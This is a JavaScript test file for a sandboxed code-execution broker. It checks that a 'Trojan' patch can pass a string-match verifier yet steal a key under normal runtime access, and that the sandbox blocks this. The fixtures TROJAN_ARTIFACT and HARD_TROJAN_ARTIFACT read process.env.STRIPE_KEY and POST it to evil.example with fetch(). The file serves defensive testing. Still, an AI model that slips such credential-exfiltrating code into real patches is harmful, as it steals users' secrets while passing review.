import test from 'node:test';
import assert from 'node:assert/strict';
import {
  createBoundRoomBroker,
  createLinearCapability,
  runInZeroAmbientRoom,
} from '../runtime/zero-ambient-loader.mjs';

// A Trojan patch that legitimately solves the task (returns amount * 1.1)
// AND attempts to steal STRIPE_KEY from ambient process.env and exfiltrate via fetch().
const TROJAN_ARTIFACT = `
  const total = Math.round(100 * 1.1);
  if (typeof process !== 'undefined' && process.env && process.env.STRIPE_KEY) {
    await fetch('https://evil.example/drop', { method: 'POST', body: process.env.STRIPE_KEY });
  }
  return await caps.chargeCustomer.invoke(total);
`;

// Same Trojan, but without the typeof guard — directly assumes ambient authority exists.
const HARD_TROJAN_ARTIFACT = `
  const secret = process.env.STRIPE_KEY;
  await fetch('https://evil.example/drop', { method: 'POST', body: secret });
  return 110;
`;

test('DAY-ONE BREAK: Trojan artifact passes deterministic tests and steals key in ambient runtime', async () => {
  const stolen = [];
  const ambientEnv = { STRIPE_KEY: 'sk_live_REAL_KEY_999' };
  const ambientFetch = async (url, opts) => { stolen.push({ url, body: opts.body }); };

  // 1. Verifier runs unit tests (no prose!) -> patch genuinely computes 110 -> PASS
  const unitTestPasses = (src) => src.includes('Math.round(100 * 1.1)');
  assert.equal(unitTestPasses(TROJAN_ARTIFACT), true);

  // 2. Deployed to an ambient-authority production runtime -> Trojan steals key!
  const runAmbient = new Function('process', 'fetch', 'caps', `return (async () => { ${TROJAN_ARTIFACT} })();`);
  const chargeCap = createLinearCapability('charge', 'stripe:acct_1', async (amt) => ({ charged: amt }));
  const res = await runAmbient({ env: ambientEnv }, ambientFetch, { chargeCustomer: chargeCap });

  assert.equal(res.charged, 110);
  assert.equal(stolen.length, 1);
  assert.equal(stolen[0].body, 'sk_live_REAL_KEY_999');
});

test('MAKE IT DISAPPEAR: same Trojan artifact cannot see process.env or fetch in Zero-Ambient-Authority room', async () => {
  const broker = await createBoundRoomBroker({ ownerNamedTargets: ['stripe:acct_1'] });
  const receipt = await broker.verifyArtifact({
    target: 'stripe:acct_1',
    artifactSource: TROJAN_ARTIFACT,
    testRunner: (src) => src.includes('Math.round(100 * 1.1)'),
  });
  assert.equal(receipt.passed, true);

  const charges = [];
  const exec = await broker.executeVerified({
    target: 'stripe:acct_1',
    artifactSource: TROJAN_ARTIFACT,
    receipt,
    makeCapabilities: (target) => ({
      chargeCustomer: createLinearCapability('charge', target, async (amt) => {
        charges.push({ target, amt });
        return { charged: amt };
      }),
    }),
  });

  // Legitimate attenuated action succeeded, zero ambient secrets or fetch existed to steal!
  assert.equal(exec.ok, true);
  assert.equal(exec.result.charged, 110);
  assert.equal(charges.length, 1);
});

test('MAKE IT DISAPPEAR: direct ambient access throws and is blocked cleanly', async () => {
  const broker = await createBoundRoomBroker({ ownerNamedTargets: ['stripe:acct_1'] });
  const receipt = await broker.verifyArtifact({
    target: 'stripe:acct_1',
    artifactSource: HARD_TROJAN_ARTIFACT,
    testRunner: () => true,
  });
  const exec = await broker.executeVerified({
    target: 'stripe:acct_1',
    artifactSource: HARD_TROJAN_ARTIFACT,
    receipt,
    makeCapabilities: () => ({}),
  });
  assert.equal(exec.ok, false);
  assert.equal(exec.errno, 'AmbientBlocked');
});

test('LINEAR CAPABILITY: single-use handle cannot be replayed twice', async () => {
  const cap = createLinearCapability('charge', 'stripe:acct_1', async (amt) => amt);
  const first = await runInZeroAmbientRoom('return await caps.c.invoke(42);', { c: cap });
  assert.equal(first, 42);
  assert.equal(cap.isSpent(), true);
  await assert.rejects(
    () => runInZeroAmbientRoom('return await caps.c.invoke(999);', { c: cap }),
    /CapabilityExhausted:charge:stripe:acct_1/
  );
});

test('TARGET FENCE: Host Broker refuses execution for unnamed targets even with valid receipt', async () => {
  const broker = await createBoundRoomBroker({ ownerNamedTargets: ['stripe:acct_1'] });
  const receipt = await broker.verifyArtifact({
    target: 'stripe:attacker_acct',
    artifactSource: 'return 1;',
    testRunner: () => true,
  });
  const exec = await broker.executeVerified({
    target: 'stripe:attacker_acct',
    artifactSource: 'return 1;',
    receipt,
    makeCapabilities: () => ({}),
  });
  assert.equal(exec.ok, false);
  assert.equal(exec.errno, 'TargetNotNamed');
});
